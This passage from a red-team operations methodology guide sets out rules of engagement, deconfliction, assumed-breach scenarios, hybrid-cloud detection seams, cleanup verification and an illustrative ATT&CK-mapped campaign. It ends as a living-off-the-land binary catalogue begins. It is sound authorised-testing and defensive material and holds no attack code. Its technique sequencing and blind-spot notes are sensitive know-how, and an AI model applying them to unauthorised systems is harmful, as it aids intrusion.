> Reading the table: the operation was not "detected" or "undetected" — it was detected at three steps and blind at two, with MTTD ranging from 1 minute to never. Any report that collapses this into a single verdict has destroyed the measurement the operation was bought to produce.

### Report quality gates
| Gate | Check | Owner |
|---|---|---|
| Timeline integrity | Operator and defender clocks reconciled; skew stated on cover | Scribe + white cell |
| Evidence linkage | Every finding links to at least one artefact ID | Lead |
| Negative results present | Blocked / blind / abandoned paths all present | Lead |
| No overclaim | No attribution, capability, or coverage claim beyond what was executed | Sponsor reviewer |
| Cleanup attestation | Signed host-by-host, not bulk-asserted | White cell |
| Retest specificity | Each recommendation has a retest method and date | Lead + control owners |

### Deconfliction log — required fields
| Field | Purpose |
|---|---|
| Date/time (operation zone) | Correlates operator, defender, and real-incident timelines |
| Reporting party (red / white / SOC) | Separates simulated from real activity |
| Description in neutral terms | Avoids leaking operation detail into general IR channels |
| Systems / identities involved | Enables rapid separation decision |
| Decision (continue / pause thread / full stop) + decider | Auditable control record |
| Follow-up action and owner | Prevents dropped deconfliction items |

### Pre-engagement checklist — extended
| Item | Verified by | Evidence |
|---|---|---|
| Authoriser owns or may authorise every in-scope system, including cloud tenants | Legal / sponsor | Signed authorisation record |
| Third-party / supplier permissions obtained separately where their systems may be touched | Lead | Supplier permission letters filed |
| Data-handling rules reviewed against privacy law for the jurisdictions involved | Legal | Review note in plan |
| Fragile-asset list obtained from operations owners (not assumed) | White cell | Fragile list versioned with plan |
| Insurance / liability position confirmed for the operating organisation | Sponsor | Confirmation in engagement file |
| Real-incident deconfliction rota staffed for the full window, including nights if operating then | White cell lead | Rota attached to plan |
| Emergency stop phrase tested end to end before window opens | Lead + white cell | Test log entry |

### Rules of engagement design — clause-by-clause guide
| Clause | Design decision required | Weak version to reject |
|---|---|---|
| Authorisation | Named legal entity + named authoriser + validity window | "The CISO approved it verbally" |
| Scope | Enumerated networks, tenants, identities, applications + explicit exclusions | "Test the corporate environment" |
| Permitted tactics | Categories permitted, categories prohibited, categories requiring real-time white-cell approval | Unbounded "any technique" |
| Timing | Window, hours, time zone, blackout periods | No timing clause at all |
| Data handling | View / sample / never-touch tiers per data class | "Do not steal data" with no tiers |
| Impact limits | Named prohibitions (no destruction, no real transfer, no outage) + fragile assets | Generic "avoid damage" |
| Deconfliction | Staffed rota, channel, response SLA, real-incident precedence | A single phone number |
| Stop conditions | Enumerated triggers + stop phrase + who may invoke | "Stop if something goes wrong" |
| Evidence & retention | Store, custody, retention period, disposal method | Unstated |
| Reporting & disclosure | Audience, classification, vendor-sharing permissions | Unstated |
| Extension / amendment | Versioned written amendment only | Verbal scope growth |

### Final reporting — executive summary structure
| Section | Content rule |
|---|---|
| Objective and outcome | One sentence each; outcome stated as proven / partially proven / not proven with evidence reference |
| What defenders caught | Each detected step with its MTTD; credit given with evidence |
| What defenders missed | Each blind step with the telemetry that existed and the analytic that would close it |
| The three fixes that matter most | Ranked by risk reduction, each with an owner and a retest method |
| What was not tested | Explicit list — scope exclusions, prohibited tactics, unexecuted branches |
| Cleanup and attestation | Register closed, white-cell signed, retention and disposal dates stated |

## Engagement planning artefacts — the full register
Phase 1 names the plan; this section defines every artefact that must exist, in final form, before the operation window opens. An artefact that exists only as a conversation is treated as missing. The register below is the planning gate: the white cell lead signs the register, not the narrative plan, because the register is what can be checked line by line.

| # | Artefact | Minimum contents | Author | Approver | Failure if absent |
|---|---|---|---|---|---|
| 1 | Authorisation record | Legal entity, named authoriser, validity window, ownership statement | Sponsor | Legal | No lawful basis for any active step |
| 2 | Rules of engagement (RoE) | Scope, exclusions, tactic categories, timing, data tiers, stop conditions | Operation lead | Sponsor + white cell | Every boundary dispute becomes an argument mid-operation |
| 3 | Operation concept | Objective sentence, profile, success and failure criteria, expectation note | Operation lead | Sponsor | Sponsor discovers the real objective at report time |
| 4 | Campaign plan | Phase sequence, decision points, branch paths, pacing profile | Operation lead | Sponsor + white cell | Improvised sequencing under pressure |
| 5 | ATT&CK coverage map | Planned technique per tactic, detection hypothesis per technique | Lead + scribe | White cell | Activity cannot be converted into measurement |
| 6 | Noise budget | Per-phase allowance with justification and calibration-probe plan | Operation lead | Sponsor | Tempo set by operator convenience, not by design |
| 7 | Infrastructure inventory | Every domain, host, redirector, certificate, account, with owner | Infrastructure engineer | Operation lead | Teardown becomes guesswork; residual infrastructure risk |
| 8 | Cleanup register (seeded) | One entry per planned artefact, account, and change, with removal step | Operators + lead | White cell | Cleanup designed after the fact, under time pressure |
| 9 | Evidence plan | What is logged, where, custody chain, retention and disposal dates | Scribe | White cell | Evidence gaps discovered when the report is written |
| 10 | Communications plan | Primary and fallback channels, check-in cadence, escalation order | Operation lead | White cell lead | Silence misread as success; stop phrase never arrives |
| 11 | Deconfliction procedure | Rota, channel, response SLA, real-incident precedence rule | White cell lead | Sponsor | Simulated and real activity cannot be separated in time |
| 12 | Safety plan | Fragile-asset list, abort triggers, distress protocol, rollback steps | Lead + white cell | Sponsor | Safety depends on whoever happens to be on shift |
| 13 | Measurement plan | Timestamp definitions for MTTD / MTTC / dwell per phase, clock sources | Lead + white cell | Sponsor | Metrics disputed after the fact because definitions moved |
| 14 | Retest intent note | What a fix would need to prove, and the varied-path principle | Operation lead | Sponsor | Retest designed to pass rather than to test |

### RoE amendment workflow
Scope never grows by conversation. Every change follows the same path, however urgent it feels in the moment.

| Step | Action | Record produced |
|---|---|---|
| 1 | Operator or lead identifies the need and states why the frozen plan cannot proceed | Amendment request with operational justification |
| 2 | Lead assesses safety, data-handling, and measurement effects of the change | Impact note appended to the request |
| 3 | White cell confirms deconfliction and fragile-asset implications | White-cell concurrence line |
| 4 | Sponsor approves or rejects in writing; verbal approval is logged as "not approved" | Signed amendment with new version number |
| 5 | Scribe distributes the amended RoE version to all operators and confirms receipt | Distribution record in the operation log |
| 6 | Activity under the amendment begins only after step 5 completes | First action under amendment timestamped |

### Planning timeline (relative, scale to operation length)
| When | Milestone | Gate |
|---|---|---|
| T-15 days | Objective and profile agreed with sponsor | Concept signed |
| T-10 days | Draft RoE, campaign plan, coverage map circulated to white cell | White-cell review comments closed |
| T-7 days | Infrastructure built in lab; full chain tested against mirrored egress rules | Lab proof attached to plan |
| T-5 days | Cleanup steps rehearsed in lab for every planned artefact class | Rehearsal log signed by infrastructure engineer |
| T-3 days | Deconfliction rota staffed; stop phrase tested end to end | Test entry in deconfliction log |
| T-2 days | Plan frozen and versioned; artefact register signed | Register signature is the go / no-go decision |
| T-1 day | Final sponsor confirmation of window, blackout periods, and fragile assets | Confirmation recorded in operation log |
| T-0 | Window opens; scribe starts the master timeline before the first operator action | Timeline entry zero exists |

## Threat-profile-driven emulation planning — build procedure
Emulation planning converts public reporting about a named adversary into a constrained, measurable technique set. The procedure below follows the logic of MITRE ATT&CK-based emulation planning and NIST SP 800-115 planning discipline: source first, technique second, environment fit third, safety filter always.

| Step | Action | Method detail | Output |
|---|---|---|---|
| 1 | Fix the objective before touching the profile list | A profile is chosen because its documented motive matches the objective, never because its tooling is fashionable | Objective sentence in the concept document |
| 2 | Build the candidate set from ATT&CK Groups | Filter by sector, geography, and target class relevance in published reporting | 3-5 candidate groups with source citations |
| 3 | Score candidates on three axes | Motive fit, capability fit, environment fit — each scored with a written reason, not a number alone | Ranked shortlist with rationale |
| 4 | Extract documented techniques | From the group's ATT&CK page and the underlying cited reporting; record the source for every technique | Technique candidate list with provenance |
| 5 | Separate procedure fact from analyst inference | Where reporting describes a technique but not the procedure detail, mark the procedure as "team-devised" | Provenance labels carried into the final report |
| 6 | Apply the environment filter | Remove techniques the target architecture makes impossible or meaningless; record removals | Constrained set with removal reasons |
| 7 | Apply the safety and scope filter | Remove or convert to describe-only anything violating data tiers, fragile assets, or prohibited categories | Final executable set + describe-only set |
| 8 | Sequence into a campaign | Order techniques into phases with branch points; one primary path, two rehearsed branches | Campaign plan draft |
| 9 | Write the detection hypothesis per technique | For each technique: expected telemetry, expected analytic, expected time-to-detect class | Coverage map complete |
| 10 | Brief the sponsor on exclusions | What the real group does that this operation will not do, and why | Expectation note signed |

### ATT&CK mapping worksheet — required fields per technique
| Field | Content rule |
|---|---|
| Technique ID and name | Primary tactic assigned; secondary tags allowed for reporting only |
| Source | ATT&CK procedure example or cited reporting; "team-devised" if no source exists |
| Procedure summary | What the operator will actually do, in two sentences or fewer |
| Environment precondition | The configuration or access that must exist for the technique to be meaningful |
| Detection hypothesis | Telemetry expected, analytic expected, and the result that counts as "detected" |
| Noise class | Low / medium / high, charged against the phase noise budget |
| Data-tier check | Confirmation the technique touches no never-touch data class |
| Cleanup entry ID | Link to the cleanup register entry created at planning time |
| Branch behaviour | What happens on block, on detection, and on unexpected success |

### Fidelity levels — what "emulating group X" may honestly claim
| Level | Claim allowed | Requirement |
|---|---|---|
| Inspired-by | "Techniques drawn from reporting on X" | Technique list sourced; sequencing is the team's own |
| Procedure-matched | "Procedures follow published reporting on X for the listed techniques" | Procedure-level sources for each technique; deviations listed |
| Campaign-matched | "Phase order, tempo, and targeting logic follow the documented campaign pattern of X" | Campaign-level reporting exists and is cited; pacing profile derived from it |
| Full emulation | Reserved; almost never claimable in a commercial engagement window | Would require the group's full capability range and dwell — state plainly that this level is not offered |

### Technique triage outcomes
| Outcome | Meaning | Report treatment |
|---|---|---|
| Execute | In scope, safe, measurable | Full Evidence -> Finding -> Path entry |
| Adapt | Real technique, procedure adjusted for safety or environment | Executed; adaptation and its fidelity cost stated |
| Describe-only | Real technique, not executed (safety, scope, or data tier) | Listed under "not tested" with the compensating hunt proposed |
| Exclude | Not part of the profile, or prohibited by doctrine (for example destructive impact) | Not claimed anywhere; exclusion reason in the plan |

## Assumed-breach scenarios — catalogue and honest bounds
An assumed-breach start trades initial-access measurement for internal-depth measurement. The catalogue below exists so the sponsor chooses the trade knowingly. Every scenario row states what the start cannot prove; the report must repeat that bound verbatim in its scope section.

| Scenario | Starting position granted | Best-fit objective | Controls genuinely tested | Controls NOT tested (state in report) |
|---|---|---|---|---|
| AB-1: Standard user, workstation | Domain user on a standard workstation, business hours | Internal detection depth, lateral movement resistance | Discovery, escalation, movement, collection analytics | Perimeter, mail gateway, initial-access controls |
| AB-2: Standard user, remote / VPN context | Authenticated remote session as a standard user | Remote-access path and internal segmentation | VPN / ZTNA policy, internal segmentation, IdP session controls | Endpoint build quality of the unmanaged-device population |
| AB-3: Server-side service identity | Service account context on one application server | Service-account hygiene and tiering | Service-account scope, server-to-server movement controls | Workstation hardening, user behaviour controls |
| AB-4: Cloud identity only | Standard cloud user, no on-prem foothold | Cloud control-plane detection | IdP analytics, cloud audit coverage, conditional access | All on-prem endpoint and network controls |
| AB-5: Help-desk resettable user | User whose password the help desk will reset on request | Identity recovery process integrity | Help-desk verification procedure, reset audit trail | Password strength policy (the reset bypasses it by design) |
| AB-6: Insider with legitimate data access | Role identity with genuine access to adjacent data | Insider-threat detection and DLP | Access analytics, DLP, out-of-role access alerting | Anything about external adversaries |
| AB-7: Compromised supplier account | Vendor account with its normal remote-access rights | Third-party path monitoring | Vendor session recording, jump-host controls, vendor identity analytics | The supplier's own internal security (out of scope by definition) |
| AB-8: Post-ransomware foothold (tabletop-plus) | Foothold plus one pre-agreed noisy calibration action | Full IR process measurement end to end | Escalation, declaration, containment workflow | Stealth detection (the calibration action announces the test) |

Assumed-breach briefing rules:
- The sponsor signs the "controls NOT tested" column, not just the scenario name.
- The starting position is granted by the white cell through a documented mechanism (provisioned account, controlled logon), never by quietly weakening a control.
- Time compression, if used, is disclosed in the report's measurement section; compressed dwell cannot support low-and-slow detection claims.
- If the operation later gains an external initial-access phase, it is planned and reported as a separate phase with its own measurement — the two are never blended into one narrative.

## Hybrid cloud and on-premises operations
Hybrid operations cross at least one seam between on-premises and cloud. Seams are where telemetry changes owner, format, and latency — and therefore where detection most often silently fails. Plan each seam as its own measurement object.

### The three seams
| Seam | What crosses it | Telemetry change | Planning requirement |
|---|---|---|---|
| Identity seam | Authentication and tokens between on-prem directory and cloud IdP (federation, sync, passthrough) | On-prem Security events vs cloud sign-in logs; different clocks and retention | Correlate one identity across both planes in the measurement plan; name the join key (UPN, object ID) |
| Network seam | Traffic between on-prem segments and cloud workloads (VPN, ExpressRoute / Direct Connect, internet egress) | Flow ownership splits between network team and cloud team | State which side logs the crossing; test the crossing in the lab where possible |
| Management seam | Admin actions via cloud console, on-prem admin tools, or hybrid agents | Cloud audit log vs on-prem change auditing; agent telemetry third | Every management action in the plan names its audit source on the plane where it lands |

### Cross-plane movement patterns (concept level)
| Pattern | ATT&CK anchor | Seam crossed | Telemetry that must be measured | Common blind spot |
|---|---|---|---|---|
| On-prem credential used against cloud services | Valid Accounts T1078 (cloud sub-techniques) | Identity | Cloud sign-in logs joined to on-prem compromise timeline | Cloud team never sees the on-prem half of the story |
| Cloud identity used to reach on-prem applications via published apps / proxy | Valid Accounts T1078.002 | Identity + network | Application proxy logs plus IdP sign-ins | Proxy logs retained for days while IdP logs retain months |
| Directory sync abuse concept (attribute or sync-account path) | Account Manipulation T1098 family | Identity | Sync service logs, directory change auditing on both sides | Sync account treated as infrastructure and excluded from monitoring |
| Hybrid agent / management tool as movement channel | Remote Services T1021 family | Management | Agent audit logs on the managed plane | Agent trusted implicitly; its actions attributed to "the platform" |
| Cloud storage as staging between planes | Data Staged T1074 family / T1530 | Network | Storage access logs plus on-prem DLP | Each plane sees half a transfer and neither alerts |

### Hybrid planning rules
| Rule | Reason |
|---|---|
| One timeline, two clock sources, skew stated | Cloud audit timestamps and on-prem timestamps routinely differ; unquantified skew invalidates cross-plane MTTD |
| Log latency measured per plane before any "not detected" claim | Some cloud audit services deliver events minutes to hours late; absence of an event is not absence of logging |
| Retention asymmetry recorded | If one plane retains 30 days and the other 1 year, retro-hunt scope differs per plane — say so in the report |
| Test tenant preferred for control-plane changes | Federation, app-registration, and consent changes are rehearsed in a test tenant before any production-tenant step is even proposed |
| Cost and quota cap agreed for cloud actions | Runaway resource creation is both a safety and a billing incident; the cap is an abort trigger, not a guideline |
| Objective proof defined per plane | A marker read in cloud storage and a marker read on a file server are different proofs with different owners |

## Third-party and supplier access paths
Supplier paths are in scope only with the supplier's own written permission where the supplier's systems or accounts are touched, and always with the sponsor's separate risk acceptance. The Target breach pattern (2013, public post-mortems) remains the canonical lesson: the vendor path was the soft path precisely because it was monitored like a courtesy instead of like an identity.

### Supplier path inventory — complete before any supplier-path step
| Field | Content |
|---|---|
| Supplier and service | Named organisation and the service the access supports |
| Access mechanism | VPN, jump host, SaaS console, API key, managed agent, standing account |
| Identity type | Named individual accounts, shared account, service account, federated identity |
| Sponsor-side owner | The internal owner accountable for this access existing |
| Monitoring in place | Session recording, IdP analytics, jump-host logging — as verified, not as assumed |
| Permission status | Sponsor authorisation plus supplier permission letter reference, or "sponsor systems only" |
| Test boundary | Exactly which steps run on sponsor systems, which on supplier systems (default: none) |

### Supplier-path test design
| Design choice | Default | Rationale |
|---|---|---|
| Whose account is used | A sponsor-provisioned test vendor account with production-equivalent rights | Tests the monitoring, not the supplier's staff |
| Supplier notification | Supplier informed via sponsor through the white cell, timing per RoE | Surprising a supplier's SOC creates a real incident in a third party |
| Session recording check | Verify recording exists and is retrievable before the test step | An unrecorded "recorded" session is a finding in itself |
| Off-hours use of vendor identity | Only if the profile and RoE justify it | Vendor accounts used at unusual hours are a high-value analytic — measure it deliberately |
| Data boundary | Supplier-path steps touch sponsor-side marker data only | The operation never becomes a test of the supplier's data handling |

### Findings specific to supplier paths
- Standing vendor access with no expiry or review date is reported as an identity-governance finding, not an operational footnote.
- A vendor account that bypasses the sponsor's MFA or conditional-access standard is reported at the same severity as an equivalent staff-account bypass.
- If the supplier path reaches further than the sponsor believed it could, the finding is written against the sponsor's access model — the supplier used only what it was given.

## Long-dwell, low-noise operations
Long-dwell operations exist to measure detection of patient adversaries — the APT29 pattern of weeks-to-months presence with minimal footprint. They are the most expensive operation class to run honestly and the easiest to fake by simply going slowly for three days. The design controls below keep the claim honest.

### Dwell design parameters
| Parameter | Design decision | Honesty rule |
|---|---|---|
| Total dwell target | Set from the profile's documented behaviour and the sponsor's measurement need | If the window cannot hold the target dwell, restate the objective as access-path validation |
| Activity density | Actions per day agreed in advance, matched to profile tempo | Density is a plan value, not an operator mood |
| Quiet periods | Scheduled inactivity is part of the emulation, including weekends if the profile rests then | Quiet periods count in dwell; the SOC's unstaffed hours are noted, not exploited silently |
| Check-in cadence (red internal) | Daily operator log review; weekly white-cell sync | Long dwell multiplies the chance of drift; cadence is the control |
| Persistence budget | Minimum mechanisms for the dwell target; each with expiry inside the window | No mechanism may outlive the operation window |
| Burn response over time | Pre-agreed: partial burn triggers branch plan, full burn triggers sponsor decision | A month-long operation will face this; deciding in advance prevents panic improvisation |

### Noise accounting across a long operation
| Ledger entry | Content |
|---|---|
| Opening balance | Phase noise budget from the campaign plan |
| Each action | Noise class charged, running total, operator initials |
| Calibration probes | Charged separately and labelled; they measure the SOC, not the profile |
| Defender-visible incidents | Any real-world side effect (help-desk call, user report) logged as spent noise with interest — it changed defender posture |
| Closing statement | Total noise spent vs budget, in the report's measurement appendix |

### Operator rotation and continuity
| Risk | Control |
|---|---|
| Knowledge concentrated in one operator who rotates off | Scribe log and path diagram are the continuity mechanism; a structured handover entry is mandatory at each rotation |
| Tempo drift between operators | Pacing profile is written, with per-phase action-density targets, not carried in one person's head |
| Fatigue errors in week three that never happen in week one | Two-operator rule for objective-adjacent actions regardless of operation week |
| White-cell fatigue | Deconfliction rota sized for the full window at planning time, including leave cover |

## Deconfliction and safety procedures — operational detail
Earlier sections establish that deconfliction exists. This section specifies how it runs minute to minute. The model follows the control-team pattern used in TIBER-EU / TLPT-style frameworks: a small control team, known to both sides' leadership, holding the only complete picture.

### Deconfliction message standard
Every deconfliction exchange, in either direction, carries the same fields so a tired person at 03:00 can act on it without interpretation.

| Field | Format rule |
|---|---|
| Timestamp | Operation time zone, stated once per message thread header |
| Originator | Role only (red lead / white cell / SOC duty) — never personal names in shared channels |
| Classification of event | Simulated / real / unknown — "unknown" is a valid and respected answer |
| Systems and identities | Exact identifiers, copied, not paraphrased |
| Requested decision | Continue / pause thread / full stop, with the requester's recommendation |
| Decision and decider | Recorded in the deconfliction log before action resumes |

### Real-incident overlap playbook
| Step | Action | Owner |
|---|---|---|
| 1 | SOC or white cell declares a possible real incident touching the operation environment | Declaring party |
| 2 | Red freezes all activity immediately — freeze first, classify second | Operation lead |
| 3 | White cell compares red's frozen timeline against the incident's indicators | White cell lead |
| 4 | If fully explained by the operation: white cell informs SOC duty through the agreed channel, red remains frozen until released | White cell lead |
| 5 | If any element is unexplained: the event is treated as a real incident; red's role ends and IR owns the environment | Sponsor / IR lead |
| 6 | Operation resumes only on written white-cell release, or does not resume | Sponsor |
| 7 | The overlap, its duration, and its effect on measurement are recorded and disclosed in the final report | Scribe |

### Safety stand-down levels
| Level | Trigger examples | Effect | Who may declare | Who may lift |
|---|---|---|---|---|
| Thread pause | Distress signal in one simulation thread; single fragile asset touched unexpectedly | That thread stops; other threads continue | White cell, safety observer, operation lead | White cell after review |
| Phase halt | Unexpected outage plausibly linked to an action; out-of-scope system reached | Current phase stops; position held or withdrawn per branch plan | White cell or operation lead | Sponsor + white cell jointly |
| Full stop | Real incident declared; regulator or law-enforcement involvement; stop phrase issued | All activity ends; cleanup or evidence preservation per white-cell direction | Anyone on the control team, including any operator who sees the trigger | Sponsor in writing only |

### Fragile-asset handling
| Rule | Detail |
|---|---|
| The fragile list is obtained, never assumed | Operations owners name fragile systems in writing during planning; operators do not nominate from experience |
| Fragile means observe-only by default | Reachability may be proven by marker or network evidence; interaction requires a named exception in the RoE |
| Fragile list is versioned with the plan | A system that becomes fragile mid-operation (incident, change freeze) is added by amendment, announced to all operators |
| Near-miss reporting | Any action that came closer to a fragile asset than planned is logged the same day, not at close-out |

## Purple-team handoff and detection feedback loop
Phase 11 covers the replay session itself. This section covers the standing loop around it: how detection feedback flows during the operation, how gaps are registered, and how the loop closes after the report.

### In-operation feedback (white-cell mediated)
| Feedback | Direction | Timing | Purpose | Guardrail |
|---|---|---|---|---|
| Alert fired notification | White cell -> red lead | At agreed checkpoints, not in real time by default | Keeps MTTC measurement honest; red logs and holds tempo | Red never learns which analytic fired |
| Blind-phase confirmation | White cell -> sponsor | End of each phase | Sponsor knows measurement status while correction is still possible | Defenders at large are not informed |
| Telemetry outage notice | White cell -> red lead | Immediately | Prevents red claiming a detection gap that was actually a logging outage | Outage windows are excluded from MTTD claims in the report |

### Detection-gap register — fields
| Field | Content |
|---|---|
| Gap ID | Sequential, stable across report, purple session, and retest |
| Technique | ATT&CK ID and procedure summary |
| Expected telemetry | What should have existed, per the detection hypothesis |
| Actual state | One of: telemetry absent / telemetry present, no analytic / analytic present, not fired / fired, not triaged / triaged, not acted |
| Root-cause class | Collection / detection logic / triage process / response process / staffing |
| Proposed fix | Specific analytic, log source, or process change, with owner |
| Fix verification method | Purple replay / same-path retest / variant retest / blind retest |
| Status | Open / fix proposed / fix deployed / verified closed — only a retest moves a gap to verified closed |

### Gap classification — why the class matters
| Class | Signature | Typical fix owner | Wrong fix to avoid |
|---|---|---|---|
| Collection gap | The event exists nowhere | Platform / logging engineering | Writing an analytic against a source that does not exist |
| Analytic gap | Event logged, nothing correlates or alerts | Detection engineering | Buying another sensor for data already collected |
| Triage gap | Alert fired, closed as benign or never reviewed | SOC process / staffing | Tuning the analytic quieter to reduce queue pressure |
| Response gap | Alert actioned, containment slow or blocked by process | IR process / authority design | Blaming tooling for an approval-chain delay |
| Visibility asymmetry | One plane (cloud / on-prem) saw it, the other did not | Architecture | Reporting the operation as simply "detected" |

## Retest methodology — expanded
A retest proves a specific fix, on a specific path, under stated conditions. Anything broader is a new operation and is scoped as one.

### Retest selection logic
| Question | If yes | If no |
|---|---|---|
| Did the fix change detection logic only? | Same-path retest is valid and sufficient for that gap | Continue |
| Did the fix change architecture or access paths? | Variant retest required; the original path may no longer exist | Continue |
| Was the original gap a triage or response gap? | Retest must include the human process live, not a log review | Log-level verification may suffice |
| Is the claim being made "we would catch this adversary now"? | Only a blind retest supports that claim | Restate the claim to match the retest actually run |

### Retest pass and fail criteria — written before the retest runs
| Element | Rule |
|---|---|
| Pass condition | Observable event with a timestamp bound (for example: alert fires within the agreed MTTD target for that phase) |
| Fail condition | The same outcome class as the original gap, reproduced |
| Partial result | Detected later than target, or detected by a different mechanism than the fix — recorded as partial, with the mechanism named |
| Inconclusive | Telemetry outage, scope change, or white-cell intervention during the retest window — rescheduled, never silently dropped |
| Regression check | The fix's false-positive behaviour against the benign baseline is re-measured in the same retest, not assumed from the purple session |

### Retest evidence pack
| Item | Contents |
|---|---|
| Gap reference | Gap ID and the original report section |
| Fix description | What changed, when, deployed by whom |
| Retest design | Type, path, notification level, window |
| Timeline | Operator and defender timestamps, reconciled, skew stated |
| Outcome | Pass / fail / partial / inconclusive against the pre-written criteria |
| Register update | Gap status change with the retest reference — the register is the single list of what remains open |

## Cleanup and restoration verification
Cleanup is not finished when the tools are removed; it is finished when the environment is verifiably back to its pre-operation state and the white cell has signed that claim host by host. NIST SP 800-115's reporting discipline applies equally to restoration: assertions without verification are not results.

### Verification method per artefact class
| Artefact class | Removal action | Verification method | Verifier |
|---|---|---|---|
| Test / created accounts | Disable, then delete per sponsor policy | Directory query shows absence; IdP audit shows the deletion event | White cell with directory access |
| Persistence mechanisms | Remove per register entry | Autoruns / service / task enumeration diffed against the pre-operation baseline capture | Operator + white cell jointly |
| Planted markers and staged files | Delete from every staging location | File search by marker name and hash across touched hosts returns nothing | White cell spot-check on a sample, full search by operators |
| Tools and payloads on target | Delete and overwrite per sponsor policy where required | Host artefact sweep against the infrastructure and tooling inventory | Operator, evidenced in the log |
| Cloud changes (apps, roles, federation test objects) | Revert using the exact revert step recorded at creation | Cloud audit log shows the revert event; configuration export diffed against baseline | White cell with cloud audit access |
| Firewall / proxy exceptions for operation infrastructure | Remove rules and allowlist entries | Rulebase export diffed against baseline; no operation destination remains allowlisted | Network owner |
| Operation infrastructure | Wipe hosts, release or park domains, revoke certificates per policy | Inventory line-by-line closure; passive DNS / CT spot check after teardown | Infrastructure engineer + lead |
| Evidence and target data held by red team | Retain per evidence plan, then destroy at retention end | Destruction certificate with method and witness | White cell witness |

### Restoration confirmation sequence
| Step | Action | Proof |
|---|---|---|
| 1 | Operators execute the cleanup register top to bottom, logging each item | Per-item log entries with timestamps |
| 2 | Baseline diff: host, directory, cloud, and rulebase states compared to pre-operation captures | Diff output filed; every difference explained as operation-related (removed) or pre-existing |
| 3 | White cell independently samples a proportion of hosts and all objective-adjacent systems | Sampling record signed |
| 4 | Sponsor receives the cleanup attestation with any open items named — an attestation with open items is honest; a false clean attestation is a firing offence | Signed attestation |
| 5 | Residual-access sweep after an interval (for example one reboot cycle and one credential-rotation cycle) confirms nothing reactivates | Sweep record appended to the report file |
| 6 | Retest of one removed persistence class in the lab only, if defenders want the artefact for training | Training artefact sanitised and transferred under the evidence plan |

## Worked end-to-end campaign walkthrough — hybrid objective, multi-week (illustrative)
A complete campaign from concept to retest, showing how the sections above combine. All names, hosts, and times are synthetic and illustrative of method; the structure, decision points, and measurement discipline are the content.

Campaign frame:
| Element | Value (illustrative) |
|---|---|
| Objective | Prove controlled read access to a sample record in a cloud-hosted finance data store, starting external, without bulk collection |
| Profile | Patient, identity-focused espionage pattern (APT29-like, procedure-matched level for listed techniques only) |
| Duration | 15 business days, business hours, single time zone |
| Starting position | External; no granted foothold |
| Noise budget | Low for access and discovery; medium permitted only in the movement phase |
| Proof standard | One designated marker record, photographed with host and clock; no copies retained |
| Explicit exclusions | No destructive technique, no real financial transaction, no supplier-system contact |

### Campaign timeline
| Day | Phase | Operator action (concept level) | ATT&CK | Defender-visible result | Decision / note |
|---|---|---|---|---|---|
| 1-2 | Recon | Passive external mapping: public records, certificate transparency, published application endpoints | T1593, T1589 | None on target | Two candidate access paths ranked; valid-account path preferred per profile |
| 3 | Access prep | Lab rehearsal of the access procedure against a mirrored IdP configuration | — (lab) | None | Procedure validated; cleanup entries seeded |
| 4 | Access | Targeted phishing simulation to the enumerated population with scoped proof page | T1566.002 | Gateway allowed; one user reported via the staffed channel in 22 minutes | Report rate itself recorded as a detection data point |
| 4 | Access | One credential obtained within scope; first cloud sign-in from operator infrastructure | T1078 (cloud) | IdP logged; impossible-travel analytic did not fire (ASN allowlisted for remote work) | Gap G-01 opened: analytic gap, IdP correlation |
| 5 | Discovery (cloud) | Throttled cloud control-plane discovery over one business day | T1580, T1526 family | Cloud audit logged all calls; no analytic | Logged, not detected; pacing held to profile |
| 6-7 | Discovery (hybrid seam) | Identity-seam mapping: which on-prem groups sync to which cloud roles | T1087.004 | Sync-service logs present; unmonitored | Gap G-02 opened: visibility asymmetry at the identity seam |
| 8 | Movement | Cloud identity used to reach an on-prem published application through the application proxy | T1078.002 | Proxy logged the session; IdP and proxy logs never correlated by any analytic | Seam finding confirmed with evidence from both planes |
| 9 | — | Deliberate calibration probe: one known-noisy discovery burst | T1018 (burst) | Alert fired in 9 minutes; triaged as benign in 40 minutes, closed | Gap G-03 opened: triage gap — the SOC can see, but closes too fast |
| 10 | Movement | Quiet path resumed; reach the segment adjacent to the objective store | T1021.002 | 4624 Type 3 logged; first-seen user-host analytic absent | Gap G-04 opened: analytic gap, lateral movement |
| 11 | Collection | Marker record located; access proven by read of the designated record only | T1005 / T1530 | Storage access log recorded the read; DLP canary on the marker fired in 6 minutes | Objective proof secured; white cell notified; activity frozen at objective |
| 12 | Close-out | Cleanup register executed; cloud test objects reverted; accounts removed | — | Revert events present in cloud audit | Baseline diff clean except one orphaned test app registration — removed and re-verified |
| 13 | Reporting | Correlated timeline built; clock skew between cloud audit and on-prem logs quantified at 3 minutes and stated | — | — | All cross-plane MTTD values carry the skew note |
| +14 days | Purple | Replay of days 4, 9, 10 techniques with defenders watching live telemetry; one analytic tuned per gap | — | Tuned IdP correlation fires on replay in 5 minutes | G-01 fix deployed to hunt-only mode pending false-positive review |
| +30 days | Retest | Blind variant retest: same tactic family, different technique variant, defenders uninformed beyond white cell | — | Alert in 14 minutes via the tuned correlation; triage held open until white-cell confirmation | G-01 verified closed; G-03 retested separately as a process exercise |

### What this campaign demonstrates
- The decisive findings were seam findings: each plane's logging worked, and the joins between planes did not. Hybrid operations should budget their measurement effort at the seams, not inside the planes.
- The calibration probe (day 9) separated three different failure classes that a single "detected / not detected" verdict would have merged: detection worked, triage failed.
- The one cleanup miss (day 12) was found by the baseline diff, not by memory — the verification method, not operator diligence, is what closed the register honestly.
- The retest closed exactly one gap (G-01) and said so. G-03 required a process retest of a different kind; claiming both closed from one retest would have been the classic overclaim this file exists to prevent.


## Deep dive — LOLBin catalogue: living-off-the-land binaries by function
The technique tables above name living-off-the-land execution as a family.
This deep dive is the catalogue behind that family: the signed Windows
binaries an operator can realistically reach for, organised by what they do
for the operation, with the invocation forms documented by the LOLBAS
project (lolbas-project.github.io — the canonical community catalogue,
cross-checked entry by entry for this section) and the ATT&CK technique
each use maps to. Most entries sit under T1218 (System Binary Proxy
Execution) and its sub-techniques; download uses sit under T1105 (Ingress
Tool Transfer).

Read this section with three standing cautions:
- A LOLBin is not invisible. Every entry below is signed, common, and
  therefore heavily baselined by defenders; the detection pairing table at
  the end of this deep dive is part of the technique, not an appendix.
- Presence varies. Developer and .NET Framework tools (msbuild, installutil,
  regasm) exist only where the Framework or Visual Studio components are
  installed; server and workstation builds differ; and at least one classic
  entry (WMIC) no longer exists on current Windows at all — see the dated
  note in the installation-utilities family.
- LOLBAS documents capability, not permission. Every use below still needs
  scope, a detection hypothesis, and a cleanup entry, exactly like any
  other technique in this file.

### Family 1 — Download and staging
These binaries fetch a remote file or copy one across locations without any
